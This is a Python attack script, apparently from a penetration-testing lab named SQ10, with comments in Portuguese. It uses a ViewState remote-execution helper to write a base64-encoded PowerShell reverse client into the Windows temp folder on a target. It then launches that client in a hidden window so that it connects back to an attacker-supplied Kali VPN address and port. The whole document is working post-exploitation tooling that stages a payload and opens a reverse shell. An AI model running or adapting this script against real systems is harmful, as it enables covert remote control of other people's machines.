#!/usr/bin/env python3
"""Inicia um cliente de relay temporário no stream-web da SQ10."""

import argparse
import base64
import ipaddress
from pathlib import Path
import uuid

import sq10_viewstate_exec as remote


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--kali-vpn-ip", required=True)
    parser.add_argument("--gateway-ip", required=True)
    parser.add_argument("--reverse-port", type=int, default=45679)
    args = parser.parse_args()
    ipaddress.ip_address(args.kali_vpn_ip)
    ipaddress.ip_address(args.gateway_ip)
    if not 1 <= args.reverse_port <= 65535:
        parser.error("reverse-port fora do intervalo TCP")

    source = Path(__file__).with_name("sq10_reverse_client.ps1")
    payload = base64.b64encode(source.read_bytes()).decode("ascii")
    remote_path = rf"C:\Windows\Temp\sq10_relay_{uuid.uuid4().hex[:10]}.ps1"
    write = (
        f"[IO.File]::WriteAllBytes('{remote_path}',"
        f"[Convert]::FromBase64String('{payload}'));"
        f"(Get-Item '{remote_path}').Length"
    )
    if remote.main(write):
        raise SystemExit("Falha ao gravar o cliente no laboratório")
    launch = (
        "$p=Start-Process -FilePath 'powershell.exe' -WindowStyle Hidden "
        "-PassThru -ArgumentList @('-NoProfile','-NonInteractive','-File',"
        f"'{remote_path}','-KaliVpnIp','{args.kali_vpn_ip}',"
        f"'-GatewayIp','{args.gateway_ip}','-ReversePort','{args.reverse_port}');"
        "$p.Id"
    )
    if remote.main(launch):
        raise SystemExit("Falha ao iniciar o cliente no laboratório")
    print("Script remoto para remoção ao final:", remote_path)


if __name__ == "__main__":
    main()
